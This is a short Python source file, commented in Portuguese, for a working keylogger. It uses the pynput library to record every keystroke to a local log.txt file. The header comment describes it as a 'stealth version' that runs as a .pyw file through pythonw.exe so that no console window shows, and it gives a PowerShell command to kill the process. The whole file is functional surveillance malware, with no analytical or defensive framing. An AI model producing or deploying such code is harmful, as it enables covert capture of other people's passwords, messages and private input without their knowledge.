# Versão furtiva: a extensão .pyw é executada pelo pythonw.exe, sem janela de console.
# Para encerrar: Get-Process pythonw -ErrorAction SilentlyContinue | Stop-Process -Force

from pynput import keyboard

IGNORAR = [
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.cmd,
    keyboard.Key.caps_lock,
]


def on_press(key):
    try:
        caractere = key.char
    except AttributeError:
        caractere = None

    with open("log.txt", "a", encoding="utf-8") as f:
        if caractere:
            f.write(caractere)
        elif key == keyboard.Key.space:
            f.write(" ")
        elif key == keyboard.Key.enter:
            f.write("\n")
        elif key == keyboard.Key.tab:
            f.write("\t")
        elif key == keyboard.Key.backspace:
            f.write(" [BACKSPACE] ")
        elif key == keyboard.Key.esc:
            f.write("[ESC]")
        elif key in IGNORAR:
            pass
        else:
            f.write(f"[{key}]")


def main():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    main()
